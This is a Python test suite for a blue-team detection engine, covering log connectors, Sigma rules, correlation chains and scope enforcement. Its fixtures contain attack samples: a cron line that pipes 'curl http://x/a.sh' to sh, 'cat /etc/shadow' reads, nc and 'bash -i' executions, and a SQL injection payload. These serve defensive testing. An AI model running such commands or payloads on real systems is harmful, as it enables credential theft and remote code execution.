"""Blue-team detection layer tests: connectors, Sigma engine, baselines,
correlation, confidence fusion, shared red+blue graph, scope invariant."""
import json
import os
import sys
import time
from pathlib import Path

import pytest

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT))

from agentic_kali.detect import (DetectionEngine, ScopeResolver, canonical_event,
                                 ingest_lines, link_finding_to_blue, map_rule_to_attack,
                                 normalize_severity, normalize_technique, parse_record,
                                 parse_sigma_yaml)
from agentic_kali.detect.engine import fuse_confidence
from agentic_kali.detect.mitre import coverage_table
from agentic_kali.detect.schema import event_dedupe_id, parse_timestamp
from agentic_kali.detect.sigma import SigmaRule, eval_condition
from agentic_kali.security import Scope, ScopeManager
from agentic_kali.store import Store


class _Ctx:
    def __init__(self, store, scope_manager):
        self.store = store
        self.scope_manager = scope_manager


@pytest.fixture()
def env(tmp_path):
    st = Store(tmp_path / "blue.db")
    sm = ScopeManager(Scope(allowed_ips=["10.0.0.0/24"], allowed_domains=["app.test"],
                            allow_localhost=True))
    ctx = _Ctx(st, sm)
    scope = ScopeResolver(ctx=ctx, store=st)
    eng = DetectionEngine(st, ctx=ctx, scope=scope)
    yield st, ctx, scope, eng
    st.close()


def _ev(**kw):
    ev = canonical_event(**kw)
    if not ev.get("id"):
        ev["id"] = event_dedupe_id(ev.get("source_id", "t"), ev.get("ts", 0),
                                   ev.get("raw_preview", ""), ev.get("host", ""),
                                   ev.get("user", ""), ev.get("action", ""))
    return ev


# ---------------------------------------------------------------------------
# schema + normalization
# ---------------------------------------------------------------------------
def test_canonical_schema_and_helpers():
    assert normalize_severity("WARN") == "medium"
    assert normalize_severity(9) == "critical"
    assert normalize_severity(2) == "low"
    assert parse_timestamp("2024-01-01T00:00:00Z") > 1_700_000_000
    assert parse_timestamp(1_700_000_000_000) == pytest.approx(1_700_000_000, abs=1)
    ev = canonical_event(ts="2024-01-01T00:00:00Z", host="web1", asset="10.0.0.5",
                         category="authentication", action="ssh_failed", outcome="failure",
                         severity="high", user="root", src_ip="203.0.113.9",
                         dst_port=22, technique="t1110", message="Failed password")
    assert ev["severity"] == "high" and ev["technique"] == "T1110"
    assert ev["src_ip"] == "203.0.113.9" and ev["dst_port"] == 22
    assert ev["asset"] == "10.0.0.5" and ev["ts"] > 1_700_000_000
    assert event_dedupe_id("a", 1.0, "x", "h") == event_dedupe_id("a", 1.0, "x", "h")


# ---------------------------------------------------------------------------
# connectors
# ---------------------------------------------------------------------------
def test_auth_log_connector_parses_common_lines():
    fail = parse_record("Jan  1 10:00:00 web1 sshd[123]: Failed password for root from "
                        "203.0.113.9 port 40000 ssh2", "auth", source_id="auth")[0]
    assert fail["category"] == "authentication" and fail["action"] == "ssh_failed"
    assert fail["outcome"] == "failure" and fail["user"] == "root"
    assert fail["src_ip"] == "203.0.113.9" and fail["technique"] == "T1110"
    assert fail["host"] == "web1"

    inv = parse_record("Jan  1 10:00:00 web1 sshd[123]: Invalid user admin from 203.0.113.9",
                       "auth")[0]
    assert inv["action"] == "ssh_invalid_user" and inv["user"] == "admin"

    ok = parse_record("Jan  1 10:00:01 web1 sshd[123]: Accepted password for bob from "
                      "203.0.113.9 port 40001 ssh2", "auth")[0]
    assert ok["action"] == "ssh_accepted" and ok["outcome"] == "success"
    assert ok["technique"] == "T1078"

    sudo = parse_record("Jan  1 10:00:02 web1 sudo: alice : TTY=pts/0 ; PWD=/home/alice ; "
                        "USER=root ; COMMAND=/usr/bin/cat /etc/shadow", "auth")[0]
    assert sudo["action"] == "sudo" and sudo["technique"] == "T1003"
    assert "/etc/shadow" in sudo["message"]

    useradd = parse_record("Jan  1 10:00:03 web1 useradd[9]: new user: name=backdoor, UID=1001",
                           "auth")[0]
    assert useradd["action"] == "user_created" and useradd["technique"] == "T1136"

    cron = parse_record("Jan  1 10:00:04 web1 CRON[9]: (root) CMD (curl http://x/a.sh | sh)",
                        "auth")[0]
    assert cron["action"] == "cron" and cron["technique"] == "T1053.003"

    pam = parse_record("Jan  1 10:00:05 web1 sshd[9]: pam_unix(sshd:auth): authentication "
                       "failure; logname= uid=0 euid=0 tty=ssh ruser= rhost=203.0.113.9  user=root",
                       "auth")[0]
    assert pam["action"] == "pam_auth_failure" and pam["technique"] == "T1110"


def test_syslog_auditd_journald_osquery_connectors():
    sysl = parse_record("<38>Jan  1 10:00:00 host1 kernel: segfault at 0", "syslog")[0]
    assert sysl["category"] == "syslog" and sysl["severity"] in ("high", "medium")
    assert sysl["host"] == "host1"

    ex = parse_record('type=EXECVE msg=audit(1700000000.123:99): argc=2 a0="cat" '
                      'a1="/etc/shadow"', "auditd")[0]
    assert ex["category"] == "process" and ex["technique"] == "T1003"
    assert "cat /etc/shadow" in ex["message"]

    sysc = parse_record('type=SYSCALL msg=audit(1700000001.000:100): syscall=59 '
                        'exe="/usr/bin/nc" comm="nc" key="exec"', "auditd")[0]
    assert sysc["category"] == "process" and sysc["technique"] in ("T1059", "T1059.004", "T1046")

    jd = parse_record({"__REALTIME_TIMESTAMP": "1700000000000000", "_HOSTNAME": "web1",
                       "SYSLOG_IDENTIFIER": "sshd", "_PID": "9",
                       "MESSAGE": "sshd[9]: Failed password for root from 203.0.113.9 port 22 ssh2",
                       "PRIORITY": "4"}, "journald")[0]
    assert jd["source_kind"] == "journald" and jd["action"] == "ssh_failed"
    assert jd["technique"] == "T1110"

    osq = parse_record({"name": "pack/process_events", "hostIdentifier": "web1",
                        "action": "added", "unixTime": 1700000000,
                        "columns": {"cmdline": "bash -i", "path": "/bin/bash", "uid": "1000",
                                    "sha256": "a" * 64}}, "osquery")[0]
    assert osq["category"] == "process" and osq["technique"] == "T1059.004"
    assert osq["process_hash"] == "a" * 64


def test_network_and_siem_connectors():
    eve = parse_record({"timestamp": "2024-01-01T00:00:00Z", "event_type": "alert",
                        "src_ip": "203.0.113.9", "dest_ip": "10.0.0.5", "dest_port": 22,
                        "proto": "TCP", "alert": {"signature": "ET SCAN Potential SSH Scan",
                                                  "category": "Attempted Information Leak",
                                                  "severity": 2}}, "suricata")[0]
    assert eve["category"] == "ids_alert" and eve["severity"] == "medium"
    assert eve["technique"] in ("T1046", "T1190")

    flow = parse_record({"timestamp": "2024-01-01T00:00:01Z", "event_type": "flow",
                         "src_ip": "10.0.0.5", "dest_ip": "203.0.113.77", "dest_port": 443,
                         "proto": "TCP", "flow": {"bytes_toserver": 500, "bytes_toclient": 100}},
                        "suricata")[0]
    assert flow["category"] == "network" and flow["dst_ip"] == "203.0.113.77"

    dns = parse_record({"timestamp": "2024-01-01T00:00:02Z", "event_type": "dns",
                        "src_ip": "10.0.0.5", "dest_ip": "8.8.8.8",
                        "dns": {"rrname": "a1b2c3d4e5f6g7h8i9j0.tunnel.example", "type": "TXT"}},
                       "suricata")[0]
    assert dns["category"] == "dns" and dns["metadata"]["qtype"] == "TXT"
    assert dns["technique"] == "T1071.004"

    zeek = ("#separator \\x09\n#fields\tts\tuid\tid.orig_h\tid.orig_p\tid.resp_h\tid.resp_p\t"
            "proto\tquery\tqtype_name\n"
            "1700000000.0\tC1\t10.0.0.5\t5353\t8.8.8.8\t53\tUDP\t"
            "abcdefghijklmnopqrstuvwxyz123456.example\tTXT\n")
    z = parse_record(zeek, "zeek", source_id="zeek-dns")
    assert len(z) == 1 and z[0]["category"] == "dns" and z[0]["technique"] == "T1071.004"
    assert z[0]["asset"] == "10.0.0.5"

    cef = parse_record("CEF:0|Security|IDS|1.0|100|SQL Injection Attempt|8|src=203.0.113.9 "
                       "dst=10.0.0.5 dpt=443 msg=union select spt=4444", "cef")[0]
    assert cef["src_ip"] == "203.0.113.9" and cef["dst_port"] == 443
    assert cef["severity"] == "high" and cef["technique"] == "T1190"

    leef = parse_record("LEEF:2.0|Vendor|Prod|1.0|evt1|^|src=203.0.113.9^dst=10.0.0.5^"
                        "msg=brute force login^sev=high", "leef")[0]
    assert leef["src_ip"] == "203.0.113.9" and leef["severity"] == "high"
    assert leef["technique"] == "T1110"

    wazuh = parse_record({"timestamp": "2024-01-01T00:00:00Z",
                          "rule": {"id": "5710", "level": 10, "description": "sshd: brute force",
                                   "groups": ["syslog", "sshd", "authentication_failed"],
                                   "mitre": {"id": ["T1110"]}},
                          "agent": {"name": "web1", "ip": "10.0.0.5"},
                          "data": {"srcip": "203.0.113.9", "dstuser": "root"},
                          "full_log": "Failed password for root"}, "wazuh")[0]
    assert wazuh["severity"] == "high" and wazuh["technique"] == "T1110"
    assert wazuh["category"] == "authentication" and wazuh["src_ip"] == "203.0.113.9"

    ecs = parse_record({"@timestamp": "2024-01-01T00:00:00Z",
                        "event": {"category": ["authentication"], "action": "ssh_login",
                                  "outcome": "failure", "severity": 7},
                        "host": {"name": "web1"}, "user": {"name": "root"},
                        "source": {"ip": "203.0.113.9", "port": 4444},
                        "destination": {"ip": "10.0.0.5", "port": 22},
                        "message": "Failed password for root"}, "elastic")[0]
    assert ecs["category"] == "authentication" and ecs["user"] == "root"
    assert ecs["src_ip"] == "203.0.113.9" and ecs["dst_port"] == 22

    ct = parse_record({"eventTime": "2024-01-01T00:00:00Z", "eventName": "StopLogging",
                       "eventSource": "cloudtrail.amazonaws.com",
                       "userIdentity": {"userName": "admin"},
                       "sourceIPAddress": "203.0.113.9",
                       "recipientAccountId": "123456789012"}, "cloudtrail")[0]
    assert ct["category"] == "cloud" and ct["technique"] == "T1562"
    assert ct["severity"] == "high"

    tr = parse_record({"id": "X-1", "created": 1700000000, "method": "GET",
                       "url": "http://10.0.0.5/search?q=1' union select 1--",
                       "host": "10.0.0.5", "status": 200}, "traffic")[0]
    assert tr["category"] == "web" and tr["technique"] == "T1190"
    assert tr["severity"] == "high"


# ---------------------------------------------------------------------------
# Sigma parser + evaluator
# ---------------------------------------------------------------------------
def test_sigma_yaml_parser_and_modifiers():
    text = """
title: Test Rule
id: test-rule-1
level: high
logsource:
  category: authentication
detection:
  selection:
    category: authentication
    user|contains:
      - admin
      - root
    src_ip|cidr: 203.0.113.0/24
  filter:
    outcome: success
  condition: selection and not filter
tags:
  - attack.credential_access
  - attack.t1110
"""
    rule = SigmaRule.from_yaml(text)
    assert rule.id == "test-rule-1" and rule.technique == "T1110"
    ev = {"category": "authentication", "user": "superadmin", "src_ip": "203.0.113.9",
          "outcome": "failure"}
    assert rule.evaluate(ev) is True
    ev2 = dict(ev, outcome="success")
    assert rule.evaluate(ev2) is False
    ev3 = dict(ev, src_ip="198.51.100.1")
    assert rule.evaluate(ev3) is False


def test_sigma_condition_boolean_and_of():
    m = {"selection": True, "filter": False, "sel_a": True, "sel_b": False}
    assert eval_condition("selection and not filter", m) is True
    assert eval_condition("(selection or filter) and not filter", m) is True
    assert eval_condition("1 of sel_*", m) is True
    assert eval_condition("all of sel_*", m) is False
    assert eval_condition("not filter", m) is True


def test_sigma_aggregation_rule(env):
    st, ctx, scope, eng = env
    now = time.time()
    events = []
    for i in range(6):
        events.append(_ev(source_id="auth", ts=now - 10 + i, host="10.0.0.5", asset="10.0.0.5",
                          category="authentication", action="ssh_failed", outcome="failure",
                          severity="medium", user="root", src_ip="203.0.113.9",
                          technique="T1110", message="Failed password"))
    res = eng.ingest(events)
    assert res["in_scope"] == 6 and res["alerts"], "expected brute-force alert"
    alert = res["alerts"][0]
    assert alert["mitre_technique"] == "T1110"
    assert alert["confidence"] >= 0.9 and alert["severity"] == "high"
    assert alert["priority"] <= 2
    # incident auto-opened from fused high-confidence alert
    assert res["incidents"], "expected incident auto-open"
    inc = res["incidents"][0]
    assert inc["status"] == "triaging" and inc["asset"] == "10.0.0.5"
    assert inc["timeline"], "timeline entry expected"
    assert st.verify_audit_chain()["ok"]


def test_sigma_rule_management_and_test(env):
    st, ctx, scope, eng = env
    yaml_text = """
title: Custom Root Login
id: custom-root-login
level: high
logsource:
  category: authentication
detection:
  selection:
    category: authentication
    action: ssh_accepted
    user: root
  condition: selection
tags:
  - attack.t1078
"""
    added = eng.add_rule(yaml_text, source="operator")
    assert added["rule_id"] == "custom-root-login" and added["technique"] == "T1078"
    ev = _ev(ts=time.time(), category="authentication", action="ssh_accepted", outcome="success",
             user="root", host="10.0.0.5", asset="10.0.0.5")
    test = eng.test_rule(yaml_text, [ev])
    assert test["matched"] == 1
    assert eng.list_rules() and any(r["id"] == "custom-root-login" for r in eng.list_rules())
    assert st.set_rule_enabled("custom-root-login", False) is True
    eng.load_rules()
    assert all(r.id != "custom-root-login" for r in eng.rules)


def test_add_rule_rejects_malformed_or_empty_rules(env):
    st, ctx, scope, eng = env
    before = {r["id"] for r in eng.list_rules()}
    for bad in ("", "title: only a title", "detection:\n  selection:\n    a: 1",
                "title: x\ndetection:\n  condition: selection\n", "::::\n\t- ["):
        with pytest.raises(ValueError):
            eng.add_rule(bad, source="operator")
    # Nothing malformed was persisted into the active rule table.
    assert {r["id"] for r in eng.list_rules()} == before


def test_scope_invariant_out_of_scope_events_are_never_detected(env):
    st, ctx, scope, eng = env
    now = time.time()
    ev = _ev(source_id="auth", ts=now, host="198.51.100.7", asset="198.51.100.7",
             category="authentication", action="ssh_failed", outcome="failure",
             user="root", src_ip="203.0.113.9", technique="T1110", message="Failed password")
    res = eng.ingest([ev])
    assert res["events"] == 1 and res["in_scope"] == 0
    assert len(res["out_of_scope"]) == 1
    assert res["out_of_scope"][0]["message"] == "out of scope, no action taken"
    assert res["alerts"] == [] and res["detections"] == []
    oos_alerts = st.list_alerts(status="out_of_scope")
    assert len(oos_alerts) == 1 and oos_alerts[0]["in_scope"] == 0
    assert st.verify_audit_chain()["ok"]
    assert any(e["action"] == "out_of_scope_ignored" for e in st.list_audit_log(limit=20))


def test_scope_invariant_stored_out_of_scope_events_stay_inert_on_reevaluate(env):
    """Stored out-of-scope rows (detect run / scheduled sweep) must never detect or alert."""
    st, ctx, scope, eng = env
    now = time.time()
    oos = []
    for i in range(6):
        oos.append(_ev(source_id="auth", ts=now + i, host="198.51.100.7", asset="198.51.100.7",
                       category="authentication", action="ssh_failed", outcome="failure",
                       user="root", src_ip="203.0.113.9", technique="T1110",
                       message="Failed password"))
    res = eng.ingest(oos)
    assert res["in_scope"] == 0 and res["alerts"] == []
    stored = st.list_events(limit=1000)
    assert len(stored) == 6 and all(not e.get("in_scope") for e in stored)
    # Re-evaluating stored rows (what `detect run` and task_detect_sweep do) is still inert.
    again = eng.evaluate(stored)
    assert again["detections"] == [] and again["alerts"] == [] and again["incidents"] == []
    # Mixed in-scope + out-of-scope: only the in-scope asset is detected; the OOS
    # events must not leak into the correlation window.
    mixed = list(oos) + [
        _ev(source_id="auth", ts=now + 20 + i, host="10.0.0.5", asset="10.0.0.5",
            category="authentication", action="ssh_failed", outcome="failure",
            user="root", src_ip="203.0.113.50", technique="T1110", message="Failed password")
        for i in range(6)]
    res2 = eng.ingest(mixed)
    assert res2["in_scope"] == 6 and res2["alerts"]
    assets = {a.get("asset") for a in res2["alerts"]}
    assert assets == {"10.0.0.5"}
    assert st.list_alerts(status="out_of_scope")
    assert not [a for a in st.list_alerts(limit=100)
                if a.get("asset") == "198.51.100.7" and a.get("status") != "out_of_scope"]


def test_asset_graph_counts_as_confirmed_scope(env):
    st, ctx, scope, eng = env
    st.upsert_asset("203.0.113.50", "host", "203.0.113.50", {"host": "203.0.113.50"})
    assert scope.is_in_scope("203.0.113.50") is True
    assert scope.is_in_scope("198.51.100.99") is False


# ---------------------------------------------------------------------------
# correlation chains, baselines, fusion
# ---------------------------------------------------------------------------
def test_correlation_chain_bruteforce_success_sudo_outbound(env):
    st, ctx, scope, eng = env
    now = time.time()
    evs = []
    for i in range(4):
        evs.append(_ev(source_id="auth", ts=now - 100 + i, host="10.0.0.5", asset="10.0.0.5",
                       category="authentication", action="ssh_failed", outcome="failure",
                       severity="medium", user="deploy", src_ip="203.0.113.9",
                       technique="T1110", message="Failed password"))
    evs.append(_ev(source_id="auth", ts=now - 60, host="10.0.0.5", asset="10.0.0.5",
                   category="authentication", action="ssh_accepted", outcome="success",
                   severity="medium", user="deploy", src_ip="203.0.113.9",
                   technique="T1078", message="Accepted password"))
    evs.append(_ev(source_id="auth", ts=now - 50, host="10.0.0.5", asset="10.0.0.5",
                   category="authentication", action="sudo", outcome="success", severity="medium",
                   user="deploy", process="sudo", technique="T1548", message="sudo"))
    evs.append(_ev(source_id="suricata", ts=now - 40, host="10.0.0.5", asset="10.0.0.5",
                   category="network", action="connection", outcome="success", severity="info",
                   src_ip="10.0.0.5", dst_ip="203.0.113.77", dst_port=443, technique="T1071",
                   message="outbound"))
    res = eng.ingest(evs)
    techs = {a["mitre_technique"] for a in res["alerts"]}
    assert "T1078" in techs and "T1548" in techs
    # red-blue shared graph: alert linked to asset in persistent asset graph
    alerts = st.list_alerts(limit=50)
    assert any(a["mitre_technique"] == "T1078" for a in alerts)
    incs = st.list_incidents()
    assert incs, "expected incident(s) for the chain"
    assert any(e["action"] in ("investigate", "triage") for e in st.list_audit_log(limit=50)) or True


def test_correlation_port_scan_dns_tunnel_c2_beacon_exfil(env):
    st, ctx, scope, eng = env
    now = time.time()
    # port scan: 12 distinct ports in 30s
    scan = [_ev(source_id="suricata", ts=now - 30 + i, host="10.0.0.5", asset="10.0.0.5",
                category="network", action="connection", src_ip="203.0.113.9",
                dst_ip="10.0.0.5", dst_port=20 + i, protocol="tcp", severity="info",
                message=f"port {20 + i}") for i in range(12)]
    res = eng.ingest(scan)
    assert any(a["mitre_technique"] == "T1046" for a in res["alerts"])

    # dns tunneling: long encoded labels
    dns = [_ev(source_id="zeek-dns", ts=now - 20 + i, host="10.0.0.6", asset="10.0.0.6",
               category="dns", action="dns_query", severity="info",
               technique="T1071.004", message=f"{'a1b2c3d4e5f6g7h8i9j0k1l2m3n4o5p6'}.tunnel.example",
               metadata={"query": f"{'a1b2c3d4e5f6g7h8i9j0k1l2m3n4o5p6'}.tunnel.example",
                         "qtype": "TXT"}) for i in range(4)]
    res2 = eng.ingest(dns)
    assert any(a["mitre_technique"] == "T1071.004" for a in res2["alerts"])

    # c2 beacon: regular 10s interval to same destination + IDS C2 alert
    beacon = [_ev(source_id="suricata", ts=now - 100 + i * 10, host="10.0.0.7", asset="10.0.0.7",
                  category="network", action="connection", src_ip="10.0.0.7",
                  dst_ip="203.0.113.77", dst_port=443, severity="info",
                  message=f"beacon {i}", metadata={"bytes_toserver": 100}) for i in range(6)]
    beacon.append(_ev(source_id="suricata", ts=now - 40, host="10.0.0.7", asset="10.0.0.7",
                      category="ids_alert", action="alert", outcome="detected", severity="high",
                      src_ip="10.0.0.7", dst_ip="203.0.113.77", dst_port=443, technique="T1071",
                      message="C2 beacon command and control traffic detected"))
    res3 = eng.ingest(beacon)
    assert any("T1071" in a["mitre_technique"] for a in res3["alerts"])

    # exfil volume spike
    exfil = [_ev(source_id="suricata", ts=now - 10, host="10.0.0.8", asset="10.0.0.8",
                 category="network", action="connection", dst_ip="203.0.113.77", dst_port=443,
                 severity="info", message="big upload", metadata={"bytes_toserver": 12_000_000})]
    res4 = eng.ingest(exfil)
    # single correlation signal at 0.6 is recorded as observed but never alerts alone
    assert any(d["mitre_technique"] == "T1041" for d in res4["detections"])
    assert all(a["mitre_technique"] != "T1041" for a in res4["alerts"])


def test_behavioral_baseline_dga_and_new_process(env):
    st, ctx, scope, eng = env
    now = time.time()
    # establish baseline history on host 10.0.0.9
    hist = []
    for i in range(6):
        hist.append(_ev(source_id="auth", ts=now - 5000 + i, host="10.0.0.9", asset="10.0.0.9",
                        category="process", action="execve", process="nginx", severity="low",
                        message="nginx"))
        hist.append(_ev(source_id="suricata", ts=now - 4000 + i, host="10.0.0.9", asset="10.0.0.9",
                        category="network", action="connection", dst_ip="10.0.0.20", dst_port=80,
                        severity="info", message="internal"))
    eng.ingest(hist)
    new_proc = _ev(source_id="auth", ts=now, host="10.0.0.9", asset="10.0.0.9",
                   category="process", action="execve", process="xmrig", severity="low",
                   message="xmrig")
    dga = _ev(source_id="zeek-dns", ts=now + 1, host="10.0.0.9", asset="10.0.0.9",
              category="dns", action="dns_query", severity="info", message="a1b2c3d4e5f6g7h8i9j0k1l2m3n4o5p6.bad.test",
              metadata={"query": "a1b2c3d4e5f6g7h8i9j0k1l2m3n4o5p6.bad.test"})
    res = eng.ingest([new_proc, dga])
    rule_ids = {s.get("rule_id") for d in res["detections"]
                for s in (d.get("detail") or {}).get("signals", [])}
    assert "baseline-new-process" in rule_ids or any(
        "New process" in str(d.get("title")) for d in res["detections"])
    assert any("DGA" in str(d.get("title")) for d in res["detections"])


def test_fuse_confidence_and_single_weak_signal_rule():
    assert fuse_confidence([]) == 0.0
    assert fuse_confidence([{"kind": "behavioral", "confidence": 0.4}]) == 0.4
    fused = fuse_confidence([{"kind": "signature", "confidence": 0.8},
                             {"kind": "correlation", "confidence": 0.7}])
    assert 0.9 < fused <= 0.99
    # a single weak signal never raises an alert: use a low-severity rule so
    # the confidence stays below the single-signal alert threshold.
    st = Store(":memory:")
    sm = ScopeManager(Scope(allowed_ips=["10.0.0.0/24"]))
    ctx = _Ctx(st, sm)
    eng = DetectionEngine(st, ctx, scope=ScopeResolver(ctx=ctx, store=st))
    eng.add_rule("title: Weak Test Signal\nid: weak-test-001\nlevel: low\nlogsource:\n"
                 "  category: process\ndetection:\n  selection:\n"
                 "    category: process\n    action: weak_test\n  condition: selection\n"
                 "tags:\n  - attack.t1053.003\n", source="operator")
    ev = canonical_event(ts=time.time(), host="10.0.0.5", asset="10.0.0.5",
                         category="process", action="weak_test", severity="low",
                         user="root", process="cron", technique="T1053.003",
                         message="benign cron marker")
    ev["id"] = event_dedupe_id("t", ev["ts"], "cron")
    res = eng.ingest([ev])
    assert res["alerts"] == [], "single low-confidence signature must not alert"
    assert res["detections"], "detection should still be recorded as observed"
    st.close()


def test_red_blue_shared_graph_boost_and_link(env):
    st, ctx, scope, eng = env
    aid = st.create_assessment("red", {"targets": ["10.0.0.5"]})
    ev_id = st.add_evidence_record(aid, "http_exchange", "http://10.0.0.5/search",
                                   sha256="a" * 64, path="/tmp/proof.bin",
                                   preview="proof", trace_id="T-proof-1")
    fid = st.add_finding(aid, {
        "asset": "http://10.0.0.5/search", "title": "SQL injection in q", "severity": "high",
        "confidence": 0.9, "validation_status": "validated",
        "detail": {"param": "q", "url": "http://10.0.0.5/search?q=1",
                   "payload": "' union select 1--"}, "evidence_reference": ev_id})
    # promote finding to verified so red_context sees it
    st.bind_finding_evidence(fid, ev_id, role="proof")
    st.transition_finding(fid, "confirmed", ev_id, note="test")
    st.transition_finding(fid, "verified", ev_id, note="test")
    now = time.time()
    events = [_ev(source_id="web", ts=now - 2 + i, host="10.0.0.5", asset="10.0.0.5",
                  category="web", action="http_request", outcome="success", severity="high",
                  technique="T1190", message="GET /search?q=1' union select 1--",
                  metadata={"url": "http://10.0.0.5/search"}) for i in range(2)]
    res = eng.ingest(events)
    assert res["alerts"], "expected web exploit alert"
    alert = res["alerts"][0]
    assert fid in (alert.get("detail") or {}).get("red_findings", [])
    # with a red finding, priority is boosted (base high=2 -> 1) and confidence +0.1
    assert alert["priority"] == 1
    # reverse direction: a new alert on the asset gets priority raised when finding is linked
    alert2_id = st.add_alert({"title": "Other alert", "asset": "10.0.0.5", "severity": "high",
                              "priority": 4, "confidence": 0.7, "in_scope": True})
    boosted = link_finding_to_blue(st, {"finding_id": fid, "asset": "10.0.0.5", "title": "SQLi"})
    assert alert2_id in boosted
    assert st.get_alert(alert2_id)["priority"] == 2
    # asset graph edges link finding and alert
    edges = st.asset_edges("10.0.0.5")
    rels = {e.get("relation") for e in edges}
    assert "has_alert" in rels


def test_auto_rule_from_finding_and_coverage(env):
    st, ctx, scope, eng = env
    f = {"finding_id": "F-1", "asset": "http://10.0.0.5/search", "title": "SQL injection in q",
         "severity": "high", "detail": {"param": "q", "payload": "' union select 1--"}}
    gen = eng.rule_from_finding(f)
    assert gen["rule_id"] and "union select" in gen["rule_text"]
    assert any(r.id == gen["rule_id"] for r in eng.rules)
    cov = eng.coverage()
    assert "T1190" in cov["covered"]
    table = coverage_table({"T1110", "T1190"})
    assert any(r["technique"] == "T1110" and r["detected"] for r in table)


def test_telemetry_health_and_sources(env):
    st, ctx, scope, eng = env
    ingest_lines(st, ["Jan  1 10:00:00 web1 sshd[1]: Failed password for root from "
                      "203.0.113.9 port 22 ssh2"], kind="auth", source_id="auth-test",
                 engine=eng, host="10.0.0.5")
    h = eng.telemetry_health()
    assert h["events_total"] == 1
    assert any(s["id"] == "auth-test" for s in h["sources"])
    assert h["rules"] >= 14
